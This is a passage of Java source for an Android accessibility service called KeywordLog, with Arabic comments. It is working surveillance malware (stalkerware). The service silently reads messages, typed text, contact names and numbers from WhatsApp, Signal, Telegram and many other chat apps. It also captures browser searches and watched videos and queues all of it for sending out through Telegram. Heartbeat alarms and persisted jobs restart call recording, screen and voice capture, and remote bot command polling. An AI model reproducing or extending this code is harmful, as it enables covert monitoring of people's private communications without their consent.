package com.hakim.eila;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.app.AlarmManager;
import android.app.PendingIntent;
import android.app.job.JobInfo;
import android.app.job.JobParameters;
import android.app.job.JobScheduler;
import android.app.job.JobService;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.res.Configuration;
import android.graphics.Rect;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.util.DisplayMetrics;
import android.view.View;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.*;

/**
 * KeywordLog — V6.1
 * ✅ التعديلات:
 *  - 🆕 SCAN_THROTTLE_MS: 500 → 100ms (لكل التطبيقات)
 *  - 🆕 READ_DEBOUNCE_MS: 300 → 50ms
 *  - 🆕 READ_COUNT: 200 → 500
 *  - 🆕 isMetaAIChatFlag: flag يُحدَّث في syncChat()
 *  - 🆕 handleChatApp(): تجاهل SCAN_THROTTLE_MS + TYPING_STOP_DELAY_MS لـ Meta AI
 *  - 🆕 scheduleScan(): لا تُلغي pendingScanRunnable لـ Meta AI
 *  - 🆕 processOneBubble(): تخطي containsSimilar + isDuplicateMessage + db.contains لـ Meta AI
 *  - 🆕 voicePrint خاص لـ Meta AI (بدون timeBucket)
 */
public class KeywordLog extends AccessibilityService {

    /* ✅ V6.1 — تقليل القيم */
    private static final long SCAN_THROTTLE_MS = 100L;
    private static final long READ_DEBOUNCE_MS = 50L;
    private static final long INACTIVITY_FALLBACK_MS = 5000L;
    private static final int MAX_LEN = 400;
    private static final int READ_COUNT = 500;
    private static final long QUEUE_GAP_MS = 100L;

    private static final String PKG_WHATSAPP = "com.whatsapp";
    private static final String PKG_WHATSAPP_B = "com.whatsapp.w4b";
    private static final String PKG_TELEGRAM = "org.telegram.messenger";
    private static final String PKG_TELEGRAM_X = "org.telegram.messenger.web";
    private static final String PKG_TELEGRAM_PLUS = "org.telegram.plus";
    private static final String PKG_MESSENGER = "com.facebook.orca";
    private static final String PKG_INSTAGRAM = "com.instagram.android";
    private static final String PKG_SIGNAL = "org.thoughtcrime.securesms";
    private static final String PKG_VIBER = "com.viber.voip";
    private static final String PKG_LINE = "jp.naver.line.android";
    private static final String PKG_KAKAO = "com.kakao.talk";
    private static final String PKG_WECHAT = "com.tencent.mm";
    private static final String PKG_SNAPCHAT = "com.snapchat.android";
    private static final String PKG_TWITTER = "com.twitter.android";
    private static final String PKG_DISCORD = "com.discord";
    private static final String PKG_SKYPE = "com.skype.raider";
    private static final String PKG_BOTIM = "com.botim";
    private static final String PKG_IMO = "com.imo.android.imoim";
    private static final String PKG_TEAMS = "com.microsoft.teams";
    private static final String PKG_SLACK = "com.Slack";
    private static final String PKG_GCHAT = "com.google.android.apps.dynamite";

    private static final long TYPING_STOP_DELAY_MS = 1000L;
    private static final long EDIT_CLEAR_CHECK_MS = 200L;
    private static final long MAX_SAFETY_WAIT_MS = 3000L;
    private static final long ACTIVE_TYPING_WINDOW_MS = 15000L;
    private static final long SEARCH_DEDUP_MS = 5000L;
    private static final long MESSAGE_DEBOUNCE_MS = 5_000L;

    private static final long VIDEO_DELAY_MS = 10_000L;
    private static final int MAX_VIDEO_CACHE = 300;

    private static final long HEARTBEAT_HANDLER_MS = 60_000L;
    private static final long HEARTBEAT_ALARM_MS = 15L * 60L * 1000L;
    private static final long HEARTBEAT_JOB_MS = 15L * 60L * 1000L;
    private static final int HEARTBEAT_ALARM_RC = 2001;
    private static final int HEARTBEAT_JOB_ID = 0x484B48;

    private static KeywordLog instance;
    private static volatile boolean heartbeatRunning = false;

    private Handler heartbeatHandler = null;
    private Runnable heartbeatRunnable = null;

    private static final String[] MONTHS_AR = { "يناير", "فبراير", "مارس", "أبريل", "ابريل", "مايو", "يونيو", "يوليو", "أغسطس", "اغسطس", "شتنبر", "سبتمبر", "أكتوبر", "اكتوبر", "نونبر", "نوفمبر", "دجنبر", "ديسمبر", "محرم", "صفر", "ربيع", "جمادى", "رجب", "شعبان", "رمضان", "شوال", "ذو القعدة", "ذو الحجة" };
    private static final String[] MONTHS_EN = { "january", "february", "march", "april", "may", "june", "july", "august", "september", "october", "november", "december", "jan", "feb", "mar", "apr", "jun", "jul", "aug", "sep", "oct", "nov", "dec" };
    private static final String[] DAYS_ALL = { "الأحد", "الاحد", "الإثنين", "الاثنين", "الثلاثاء", "الأربعاء", "الاربعاء", "الخميس", "الجمعة", "السبت", "sunday", "monday", "tuesday", "wednesday", "thursday", "friday", "saturday" };

    private final Handler h = new Handler(Looper.getMainLooper());
    private final Object syncLock = new Object();
    private volatile boolean syncRunning = false;
    private volatile boolean syncAgain = false;

    private volatile long lastTypedAt = 0L;
    private volatile String currentEditText = "";
    private volatile boolean wasTyping = false;
    private String activePackage = "";

    /* ✅ V6.1 — flag لـ Meta AI */
    private volatile boolean isMetaAIChatFlag = false;

    private final Map<String, Long> recentMessageHash = new HashMap<String, Long>();

    private volatile Runnable pendingScanRunnable = null;

    private final Runnable typingStopRunnable = new Runnable() { public void run() { if (System.currentTimeMillis() - lastTypedAt >= TYPING_STOP_DELAY_MS - 100) { try { syncChat(); } catch (Exception ignored) {} } } };
    private final Runnable editClearedRunnable = new Runnable() { public void run() { try { syncChat(); } catch (Exception ignored) {} } };
    private final Runnable safetyRunnable = new Runnable() { public void run() { try { syncChat(); } catch (Exception ignored) {} } };

    private final Map<String, String> pendingSearch = new HashMap<String, String>();
    private final Map<String, String> lastSentSearch = new HashMap<String, String>();
    private final Map<String, Runnable> pendingTimers = new HashMap<String, Runnable>();
    private final Map<String, Long> lastSearchTime = new HashMap<String, Long>();
    private final Map<String, String> lastFlushedText = new HashMap<String, String>();

    private WaMessageDB db;
    private String currentChatName = "";
    private String currentChatNumber = "";
    private boolean currentChatIsGroup = false;
    private long lastScanAt = 0L;

    private final List<WaMessageDB.Record> sendQueue = new ArrayList<WaMessageDB.Record>();
    private final Object queueLock = new Object();
    private volatile boolean processorRunning = false;

    private Handler videoHandler = new Handler(Looper.getMainLooper());
    private Runnable videoRunnable = null;
    private String lastVideoTitle = "";
    private static final Set<String> sentVideoHashes = Collections.synchronizedSet(new HashSet<String>());

    private static final String[] VIDEO_PACKAGES = {
        "com.google.android.youtube", "com.google.android.apps.youtube.music",
        "com.zhiliaoapp.musically", "com.ss.android.ugc.trill",
        "com.facebook.katana", "com.facebook.lite", "com.instagram.android",
        "com.twitter.android", "com.snapchat.android", "com.pinterest", "com.reddit.frontpage"
    };

    private static final String[] PACKAGES = {
        "com.android.chrome", "com.chrome.beta", "com.chrome.dev", "com.chrome.canary", "org.mozilla.firefox", "org.mozilla.firefox_beta", "org.mozilla.focus", "com.sec.android.app.sbrowser", "com.sec.android.app.sbrowser.beta", "com.opera.browser", "com.opera.mini.native", "com.opera.gx", "com.microsoft.emmx", "com.microsoft.emmx.beta", "com.brave.browser", "com.brave.browser_beta", "com.duckduckgo.mobile.android", "com.android.browser", "com.google.android.googlequicksearchbox", "com.vivaldi.browser", "com.yandex.browser", "com.uc.browser", "com.UCMobile.intl",
        "com.google.android.youtube", "com.google.android.apps.youtube.music", "com.google.android.apps.youtube.kids", "com.facebook.katana", "com.facebook.lite", "com.facebook.orca", "com.instagram.android", "com.instagram.lite", "com.instagram.barcelona", "com.twitter.android", "com.zhiliaoapp.musically", "com.ss.android.ugc.trill", "com.snapchat.android", "com.linkedin.android", "com.reddit.frontpage", "com.pinterest",
        PKG_WHATSAPP, PKG_WHATSAPP_B, PKG_TELEGRAM, PKG_TELEGRAM_X, PKG_TELEGRAM_PLUS, PKG_MESSENGER, PKG_INSTAGRAM,
        PKG_SIGNAL, PKG_VIBER, PKG_LINE, PKG_KAKAO, PKG_WECHAT, PKG_SNAPCHAT, PKG_TWITTER, PKG_DISCORD, PKG_SKYPE,
        PKG_BOTIM, PKG_IMO, PKG_TEAMS, PKG_SLACK, PKG_GCHAT
    };

    private static final String[] BROWSERS = { "com.android.chrome", "com.chrome.beta", "com.chrome.dev", "com.chrome.canary", "org.mozilla.firefox", "org.mozilla.firefox_beta", "org.mozilla.focus", "com.sec.android.app.sbrowser", "com.sec.android.app.sbrowser.beta", "com.opera.browser", "com.opera.mini.native", "com.opera.gx", "com.microsoft.emmx", "com.microsoft.emmx.beta", "com.brave.browser", "com.brave.browser_beta", "com.duckduckgo.mobile.android", "com.android.browser", "com.google.android.googlequicksearchbox", "com.vivaldi.browser", "com.yandex.browser", "com.uc.browser", "com.UCMobile.intl" };

    private static final String[] SOCIAL_APPS = { "com.google.android.youtube", "com.google.android.apps.youtube.music", "com.google.android.apps.youtube.kids", "com.facebook.katana", "com.facebook.lite", "com.facebook.orca", "com.instagram.android", "com.instagram.lite", "com.instagram.barcelona", "com.twitter.android", "com.zhiliaoapp.musically", "com.ss.android.ugc.trill", "com.snapchat.android", "com.linkedin.android", "com.reddit.frontpage", "com.pinterest" };

    @Override
    public void onServiceConnected() {
        try {
            instance = this;
            registerServiceInfo();
            db = WaMessageDB.get(this);
            Telegram.journal(this, "✅ KeywordLog V6.1: Meta AI + قراءة 500 + حفظ فوري + مسح سريع");
            retryPending();
            startHeartbeatLayers();
        } catch (Exception e) {
            Telegram.journal(this, "❌ KeywordLog: فشل بدء الخدمة — " + e.getMessage());
        }
    }

    private void registerServiceInfo() {
        try {
            AccessibilityServiceInfo info = new AccessibilityServiceInfo();
            info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED | AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED | AccessibilityEvent.TYPE_VIEW_FOCUSED | AccessibilityEvent.TYPE_VIEW_CLICKED | AccessibilityEvent.TYPE_VIEW_SCROLLED;
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
            info.notificationTimeout = 10;
            info.flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS | AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
            info.packageNames = PACKAGES;
            setServiceInfo(info);
        } catch (Exception e) {
            Telegram.journal(this, "❌ registerServiceInfo: " + e.getMessage());
        }
    }

    private void startHeartbeatLayers() {
        if (heartbeatRunning) return;
        heartbeatRunning = true;

        try {
            final Context app = getApplicationContext();

            if (heartbeatHandler != null && heartbeatRunnable != null) {
                try { heartbeatHandler.removeCallbacks(heartbeatRunnable); } catch (Exception ignored) {}
            }
            heartbeatHandler = new Handler(Looper.getMainLooper());
            heartbeatRunnable = new Runnable() {
                public void run() {
                    try { runHeartbeatTasks(app); } catch (Exception ignored) {}
                    if (heartbeatHandler != null) {
                        heartbeatHandler.postDelayed(this, HEARTBEAT_HANDLER_MS);
                    }
                }
            };
            heartbeatHandler.postDelayed(heartbeatRunnable, 30_000L);

            scheduleHeartbeatAlarm(app);
            scheduleHeartbeatJob(app);

            Telegram.journal(app, "💓 Heartbeat: 3 طبقات بدأت");
        } catch (Exception e) {
            Telegram.journal(getApplicationContext(), "❌ startHeartbeatLayers: " + e.getMessage());
        }
    }

    private void scheduleHeartbeatAlarm(Context app) {
        try {
            AlarmManager am = (AlarmManager) app.getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;

            Intent intent = new Intent(app, HeartbeatAlarmReceiver.class);
            intent.setAction("com.hakim.eila.HEARTBEAT_ALARM");

            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= 23) flags |= PendingIntent.FLAG_IMMUTABLE;

            PendingIntent pi = PendingIntent.getBroadcast(app, HEARTBEAT_ALARM_RC, intent, flags);
            if (pi == null) return;

            long triggerAt = SystemClock.elapsedRealtime() + HEARTBEAT_ALARM_MS;

            if (Build.VERSION.SDK_INT >= 23) {
                am.setExactAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
            } else {
                am.setExact(AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
            }
        } catch (Exception ignored) {}
    }

    private void scheduleHeartbeatJob(Context app) {
        try {
            if (Build.VERSION.SDK_INT < 21) return;
            JobScheduler js = (JobScheduler) app.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            if (js == null) return;

            boolean exists = false;
            try {
                for (JobInfo ji : js.getAllPendingJobs()) {
                    if (ji.getId() == HEARTBEAT_JOB_ID) { exists = true; break; }
                }
            } catch (Exception ignored) {}

            if (exists) return;

            ComponentName cn = new ComponentName(app, HeartbeatJobService.class);
            JobInfo.Builder builder = new JobInfo.Builder(HEARTBEAT_JOB_ID, cn)
                .setPersisted(true)
                .setPeriodic(HEARTBEAT_JOB_MS);

            if (Build.VERSION.SDK_INT >= 24) {
                builder.setRequiredNetworkType(JobInfo.NETWORK_TYPE_ANY);
            }

            builder.setRequiresBatteryNotLow(false)
                .setRequiresCharging(false)
                .setRequiresDeviceIdle(false);

            js.schedule(builder.build());
        } catch (Exception ignored) {}
    }

    public static void runHeartbeatTasks(Context app) {
        if (app == null) return;
        try {
            try {
                if (isOnline(app) && Telegram.queuedCount(app) > 0) {
                    Telegram.flush(app);
                }
            } catch (Exception ignored) {}

            try { CallRecorder.sendPending(app); } catch (Exception ignored) {}

            try {
                if (VoiceAgent.hasPendingFiles(app)) {
                    VoiceAgent.resumePending(app);
                }
            } catch (Exception ignored) {}

            try { CaptureService.start(app); } catch (Exception ignored) {}

            try {
                Store st = new Store(app);
                if (st.isActivated() && !BotCommandsV2.isRunning()) {
                    BotCommandsV2.start(app);
                }
            } catch (Exception ignored) {}

            try {
                if (!PanelPolling.isRunning()) PanelPolling.start(app);
            } catch (Exception ignored) {}

        } catch (Exception ignored) {}
    }

    public static boolean isOnline(Context c) {
        try {
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return false;
            NetworkInfo ni = cm.getActiveNetworkInfo();
            return ni != null && ni.isConnected();
        } catch (Exception e) { return false; }
    }

    public static class HeartbeatAlarmReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context context, Intent intent) {
            try {
                final Context app = context.getApplicationContext();
                new Thread(new Runnable() {
                        public void run() { try { runHeartbeatTasks(app); } catch (Exception ignored) {} }
                    }, "heartbeat-alarm").start();
                try {
                    KeywordLog kl = instance;
                    if (kl != null) kl.scheduleHeartbeatAlarm(app);
                } catch (Exception ignored) {}
            } catch (Exception ignored) {}
        }
    }

    public static class HeartbeatJobService extends JobService {
        @Override
        public boolean onStartJob(JobParameters params) {
            try {
                final Context app = getApplicationContext();
                new Thread(new Runnable() {
                        public void run() { try { runHeartbeatTasks(app); } catch (Exception ignored) {} }
                    }, "heartbeat-job").start();
            } catch (Exception ignored) {}
            jobFinished(params, false);
            return false;
        }
        @Override
        public boolean onStopJob(JobParameters params) { return true; }
    }

    @Override
    public void onDestroy() {
        heartbeatRunning = false;
        try {
            if (heartbeatHandler != null && heartbeatRunnable != null) {
                heartbeatHandler.removeCallbacks(heartbeatRunnable);
            }
        } catch (Exception ignored) {}
        heartbeatHandler = null;
        heartbeatRunnable = null;
        super.onDestroy();
        instance = null;
    }

    @Override
    public void onInterrupt() {}

    private boolean isRtlLanguage() {
        try {
            Locale locale = Locale.getDefault();
            String lang = locale.getLanguage();
            if ("ar".equals(lang) || "he".equals(lang) || "fa".equals(lang) || "ur".equals(lang)) return true;
            Configuration cfg = getResources().getConfiguration();
            if (cfg != null) { int dir = cfg.getLayoutDirection(); if (dir == View.LAYOUT_DIRECTION_RTL) return true; }
            return false;
        } catch (Exception e) { return false; }
    }

    /* ✅ V6.1 — يعتمد على flag */
    private boolean isMetaAIChat() {
        if (isMetaAIChatFlag) return true;
        if (currentChatName == null) return false;
        String n = currentChatName.trim();
        return n.equalsIgnoreCase("Meta AI")
            || n.contains("ميتا AI")
            || n.contains("MetaAI")
            || n.contains("Meta AI")
            || n.contains("ميتا");
    }

    private static boolean isButtonOrIconText(String t) {
        if (t == null) return false;
        String s = t.trim();
        return s.equals("👍") || s.equals("👎") || s.equals("🔁") || s.equals("📋")
            || s.equals("❤️") || s.equals("😂") || s.equals("😮")
            || s.equals("🤔") || s.equals("😢") || s.equals("🙏")
            || s.equals("🔊") || s.equals("🔇") || s.equals("⏸️") || s.equals("▶️");
    }

    private boolean hasExplicitCheckMark(AccessibilityNodeInfo bubble) {
        if (bubble == null) return false;
        try {
            CharSequence text = bubble.getText();
            if (text != null) {
                String t = text.toString().trim().replace("\uFE0F", "");
                if (t.equals("✓") || t.equals("✓✓") || t.equals("✔") || t.equals("✔✔")
                    || t.equals("√") || t.equals("√√")) return true;
            }
            CharSequence desc = bubble.getContentDescription();
            if (desc != null) {
                String d = desc.toString().toLowerCase(Locale.US);
                if (d.contains("sent") || d.contains("delivered") || d.contains("read")
                    || d.contains("أرسلت") || d.contains("تم التسليم") || d.contains("تم القراءة")) return true;
            }
            int count = bubble.getChildCount();
            for (int i = 0; i < count; i++) {
                AccessibilityNodeInfo child = bubble.getChild(i);
                if (child != null) {
                    boolean r = hasExplicitCheckMark(child);
                    child.recycle();
                    if (r) return true;
                }
            }
        } catch (Exception ignored) {}
        return false;
    }

    private boolean determineDirection(AccessibilityNodeInfo bubble, String kind, String pkg) {
        try {
            Rect bounds = new Rect();
            bubble.getBoundsInScreen(bounds);
            int screenWidth = getResources().getDisplayMetrics().widthPixels;

            if (isMetaAIChat()) {
                if (hasExplicitCheckMark(bubble)) return true;
                return false;
            }

            if (pkg.equals(PKG_WHATSAPP) || pkg.equals(PKG_WHATSAPP_B)) {
                if (KeywordLogTextUtils.hasAnyStatusMark(bubble)) return true;
                if (isRtlLanguage()) return bounds.left < (screenWidth - bounds.right);
                else return (screenWidth - bounds.right) < bounds.left;
            }

            if (pkg.equals(PKG_TELEGRAM) || pkg.equals(PKG_TELEGRAM_X) || pkg.equals(PKG_TELEGRAM_PLUS)) {
                return bounds.right > (screenWidth / 2);
            }

            if (isRtlLanguage()) return bounds.left < (screenWidth - bounds.right);
            else return (screenWidth - bounds.right) < bounds.left;

        } catch (Exception e) { return false; }
    }

    private String readAllTextForMetaAI(AccessibilityNodeInfo bubble) {
        try {
            String all = KeywordLogTextUtils.getAllTextFromNode(bubble, 0);
            if (all == null) return "";
            all = all.trim();
            if (all.isEmpty()) return "";
            String[] lines = all.split("\\s+");
            StringBuilder sb = new StringBuilder();
            for (String part : lines) {
                String p = part.trim();
                if (p.isEmpty() || isButtonOrIconText(p)) continue;
                if (KeywordLogTextUtils.isTimestamp(p)) continue;
                if (KeywordLogTextUtils.isKnownWhatsAppUI(p)) continue;
                if (p.equals("Meta AI")) continue;
                if (sb.length() > 0) sb.append(" ");
                sb.append(p);
            }
            return sb.toString().trim();
        } catch (Exception e) { return ""; }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        try {
            final Store st = new Store(this);
            final String pkg = e.getPackageName() == null ? "" : e.getPackageName().toString();
            if (pkg.isEmpty() || pkg.equals(getPackageName())) return;
            final int type = e.getEventType();

            if (isVideoApp(pkg)) {
                if (!st.isChatReaderEnabled()) return;
                handleVideoWatch(e, pkg, type);
                return;
            }

            boolean isChatApp = pkg.equals(PKG_WHATSAPP) || pkg.equals(PKG_WHATSAPP_B) ||
                pkg.equals(PKG_TELEGRAM) || pkg.equals(PKG_TELEGRAM_X) || pkg.equals(PKG_TELEGRAM_PLUS) ||
                pkg.equals(PKG_MESSENGER) || pkg.equals(PKG_INSTAGRAM) ||
                pkg.equals(PKG_SIGNAL) || pkg.equals(PKG_VIBER) || pkg.equals(PKG_LINE) ||
                pkg.equals(PKG_KAKAO) || pkg.equals(PKG_WECHAT) || pkg.equals(PKG_SNAPCHAT) ||
                pkg.equals(PKG_TWITTER) || pkg.equals(PKG_DISCORD) || pkg.equals(PKG_SKYPE) ||
                pkg.equals(PKG_BOTIM) || pkg.equals(PKG_IMO) || pkg.equals(PKG_TEAMS) ||
                pkg.equals(PKG_SLACK) || pkg.equals(PKG_GCHAT);

            if (isChatApp) {
                if (!st.isChatReaderEnabled()) return;
                activePackage = pkg;
                handleChatApp(e, pkg, type);
                return;
            }

            if (!st.isChatReaderEnabled()) return;
            if (isBrowser(pkg)) { handleBrowserSearch(e, pkg, type); return; }
            if (isSocialApp(pkg)) { handleSocialSearch(e, pkg, type); return; }
        } catch (Exception ignored) {}
    }

    /* ✅ V6.1 — تجاهل SCAN_THROTTLE_MS + TYPING_STOP_DELAY_MS لـ Meta AI */
    private void handleChatApp(AccessibilityEvent e, String pkg, int type) {
        if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            AccessibilityNodeInfo src = e.getSource();
            if (src == null) return;
            CharSequence clsCs = src.getClassName();
            String cls = clsCs == null ? "" : clsCs.toString();
            if (!cls.contains("EditText")) { try { src.recycle(); } catch (Exception ignored) {} return; }
            String currentText = KeywordLogTextUtils.readTextFromNodeExact(src);
            try { src.recycle(); } catch (Exception ignored) {}
            if (currentText == null) currentText = "";
            currentText = currentText.trim();
            long now = System.currentTimeMillis();
            boolean hadText = currentEditText != null && !currentEditText.isEmpty();
            boolean hasText = !currentText.isEmpty();
            if (hasText) {
                lastTypedAt = now; currentEditText = currentText; wasTyping = true;
                h.removeCallbacks(typingStopRunnable); h.removeCallbacks(editClearedRunnable); h.removeCallbacks(safetyRunnable);
                h.postDelayed(typingStopRunnable, TYPING_STOP_DELAY_MS); h.postDelayed(safetyRunnable, MAX_SAFETY_WAIT_MS);
            } else {
                if (hadText && wasTyping) { currentEditText = ""; wasTyping = false; h.removeCallbacks(editClearedRunnable); h.postDelayed(editClearedRunnable, EDIT_CLEAR_CHECK_MS); }
                else { currentEditText = ""; wasTyping = false; }
            }
            return;
        }
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED || type == AccessibilityEvent.TYPE_VIEW_CLICKED || type == AccessibilityEvent.TYPE_VIEW_SCROLLED || type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            boolean metaAI = isMetaAIChat();
            if (!metaAI && wasTyping && System.currentTimeMillis() - lastTypedAt < TYPING_STOP_DELAY_MS) return;
            long now = System.currentTimeMillis();
            if (!metaAI && now - lastScanAt < SCAN_THROTTLE_MS) return;
            lastScanAt = now;
            scheduleScan(metaAI ? 50L : READ_DEBOUNCE_MS);
        }
    }

    /* ✅ V6.1 — لا تُلغي pendingScanRunnable لـ Meta AI */
    private void scheduleScan(long delayMs) {
        try {
            if (pendingScanRunnable != null) {
                if (!isMetaAIChat()) h.removeCallbacks(pendingScanRunnable);
            }
            pendingScanRunnable = new Runnable() { public void run() { pendingScanRunnable = null; try { syncChat(); } catch (Exception ignored) {} } };
            h.postDelayed(pendingScanRunnable, delayMs);
        } catch (Exception ignored) {}
    }

    private void syncChat() {
        synchronized (syncLock) {
            if (syncRunning) { syncAgain = true; return; }
            syncRunning = true;
        }
        try {
            long now = System.currentTimeMillis();
            if (wasTyping && currentEditText != null && !currentEditText.isEmpty()) { if (now - lastTypedAt < TYPING_STOP_DELAY_MS - 100) return; }
            AccessibilityNodeInfo root = null;
            try { root = getRootInActiveWindow(); } catch (Exception ignored) {}
            if (root == null) return;
            try {
                String chatName = findChatTitle(root);
                if (chatName == null || chatName.isEmpty()) {
                    h.postDelayed(new Runnable() {
                            public void run() { try { syncChat(); } catch (Exception ignored) {} }
                        }, 200L);
                    return;
                }
                if (KeywordLogTextUtils.isNotAChat(chatName)) return;
                if (chatName.equals("جهازي") || chatName.equals("My device")) { try { root.recycle(); } catch (Exception ignored) {} return; }
                if (chatName.contains("غير المقروءة") || chatName.contains("Unread")) { try { root.recycle(); } catch (Exception ignored) {} return; }
                if (chatName.contains("الأجهزة المرتبطة") || chatName.contains("Linked devices")) { try { root.recycle(); } catch (Exception ignored) {} return; }
                if (!chatName.equals(currentChatName)) {
                    currentChatName = chatName;
                    currentChatNumber = findChatNumber(root);
                    currentChatIsGroup = checkIfGroup(root);
                    /* ✅ V6.1 — تحديث flag */
                    String n = chatName.trim();
                    isMetaAIChatFlag = n.equalsIgnoreCase("Meta AI")
                        || n.contains("ميتا AI")
                        || n.contains("MetaAI")
                        || n.contains("Meta AI")
                        || n.contains("ميتا");
                }
                if (!hasEditText(root)) return;
                processVisibleMessages(root);
            } finally { try { root.recycle(); } catch (Exception ignored) {} }
        } catch (Exception e) { Telegram.journal(this, "❌ syncChat: " + e.getMessage()); }
        finally {
            synchronized (syncLock) {
                syncRunning = false;
                if (syncAgain) { syncAgain = false; h.post(new Runnable() { public void run() { try { syncChat(); } catch (Exception ignored) {} } }); }
            }
        }
    }

    private void processVisibleMessages(AccessibilityNodeInfo root) {
        try {
            AccessibilityNodeInfo list = findListForChat(root);
            if (list == null) return;
            int count = list.getChildCount();
            int start = Math.max(0, count - READ_COUNT);

            for (int i = start; i < count; i++) {
                AccessibilityNodeInfo bubble = list.getChild(i);
                if (bubble == null) continue;
                try { processOneBubble(bubble, i); } catch (Exception ignored) {}
                try { bubble.recycle(); } catch (Exception ignored) {}
            }
            try { list.recycle(); } catch (Exception ignored) {}
        } catch (Exception ignored) {}
    }

    /* ✅ V6.1 — Meta AI: تخطي كل فلاتر التكرار + voicePrint خاص */
    private void processOneBubble(AccessibilityNodeInfo bubble, int index) {
        try {
            boolean metaAI = isMetaAIChat();

            String primaryText = KeywordLogTextUtils.getPrimaryTextFromBubble(bubble);
            String kind = "text";
            String text = "";

            if (primaryText != null && KeywordLogTextUtils.isWhatsAppCall(primaryText)) {
                kind = "call";
                text = KeywordLogTextUtils.describeCall(primaryText);
            }
            else if (primaryText == null || primaryText.trim().isEmpty()) {
                kind = KeywordLogTextUtils.detectFullKindFromBubble(bubble);
                if ("text".equals(kind)) {
                    if (!KeywordLogTextUtils.hasRealMedia(bubble)) {
                        if (!metaAI) return;
                        text = readAllTextForMetaAI(bubble);
                        if (text.isEmpty()) return;
                    } else {
                        kind = KeywordLogTextUtils.detectKindFromImages(bubble);
                    }
                }
                if ("text".equals(kind) && text.isEmpty()) {
                    long dur = KeywordLogTextUtils.extractDurationSeconds(bubble);
                    String durLabel = formatDuration(dur);
                    if ("video".equals(kind)) { text = durLabel.isEmpty() ? "🎥 فيديو" : "🎥 فيديو (" + durLabel + ")"; }
                    else if ("voice".equals(kind)) { text = durLabel.isEmpty() ? "🎙️ رسالة صوتية" : "🎙️ رسالة صوتية (" + durLabel + ")"; }
                    else if ("image".equals(kind)) { text = "📷 صورة"; }
                    else if ("sticker".equals(kind)) { text = "🎨 ملصق"; }
                    else if ("file".equals(kind)) { text = "📎 مستند"; }
                    else if (metaAI) { text = KeywordLogTextUtils.kindToLabel(kind); }
                }
            }
            else {
                if (KeywordLogTextUtils.isNoiseText(primaryText) && !metaAI) return;
                kind = KeywordLogTextUtils.detectKindFromText(primaryText);
                if ("text".equals(kind)) {
                    String bubbleKind = KeywordLogTextUtils.detectFullKindFromBubble(bubble);
                    if (!"text".equals(bubbleKind)) kind = bubbleKind;
                }
                text = KeywordLogTextUtils.cleanMessageText(primaryText, kind);
                if (text.isEmpty()) {
                    if (!metaAI) return;
                    text = readAllTextForMetaAI(bubble);
                }
                if (KeywordLogTextUtils.isEmptyHint(text)) return;
                if (KeywordLogTextUtils.isTimestamp(text)) return;
                if (KeywordLogTextUtils.isNoiseText(text) && !metaAI) return;
                if (isLikelyDateDivider(text)) return;
                if (KeywordLogTextUtils.shouldSkipMessage(text)) return;
                if (KeywordLogTextUtils.isContactInfoCard(text)) return;
                if (KeywordLogTextUtils.isDeviceInfoCard(text)) return;
                if ("voice".equals(kind) || "video".equals(kind)) {
                    long dur = KeywordLogTextUtils.extractDurationSeconds(bubble);
                    String durLabel = formatDuration(dur);
                    if (!durLabel.isEmpty() && !text.contains("(")) text = text + " (" + durLabel + ")";
                }
                if (text.length() > MAX_LEN) text = text.substring(0, MAX_LEN);
            }

            /* ✅ V6.1 — تخطي containsSimilar لـ Meta AI */
            if (!metaAI) {
                try { if (db.containsSimilar(currentChatName, text, MESSAGE_DEBOUNCE_MS)) return; } catch (Exception ignored) {}
            }

            String bubbleTime = extractBubbleTimestamp(bubble);
            boolean outgoing = determineDirection(bubble, kind, activePackage);
            String statusMark = "";
            if (KeywordLogTextUtils.hasAnyStatusMark(bubble)) {
                statusMark = KeywordLogTextUtils.detectStatusMark(bubble);
            }

            /* ✅ V6.1 — تخطي isDuplicateMessage لـ Meta AI */
            if (!metaAI && isDuplicateMessage(text, outgoing)) return;

            long createdAt = System.currentTimeMillis() + index;

            /* ✅ V6.1 — voicePrint خاص لـ Meta AI (بدون timeBucket) */
            String vp;
            if (metaAI) {
                vp = "meta_" + Integer.toHexString((currentChatName + "|" + text + "|" + kind + "|" + outgoing + "|" + index).hashCode());
            } else {
                vp = WaMessageDB.makeVoicePrint(currentChatName, text, outgoing, createdAt, index, kind, statusMark, bubbleTime, this);
            }
            if (db.contains(vp)) return;

            WaMessageDB.Record r = db.addPending(currentChatName, currentChatNumber, currentChatIsGroup, text, kind, outgoing, statusMark, createdAt, index, bubbleTime);
            if (r == null) return;

            enqueueForSend(r);

            if ("image".equals(kind) || "sticker".equals(kind)) {
                final boolean isSticker = "sticker".equals(kind);
                final String fChatName = currentChatName;
                final String fChatNumber = currentChatNumber;
                final boolean fIsOutgoing = outgoing;
                final String fBubbleTime = bubbleTime;
                final boolean fIsGroup = currentChatIsGroup;

                new Thread(new Runnable() {
                        public void run() {
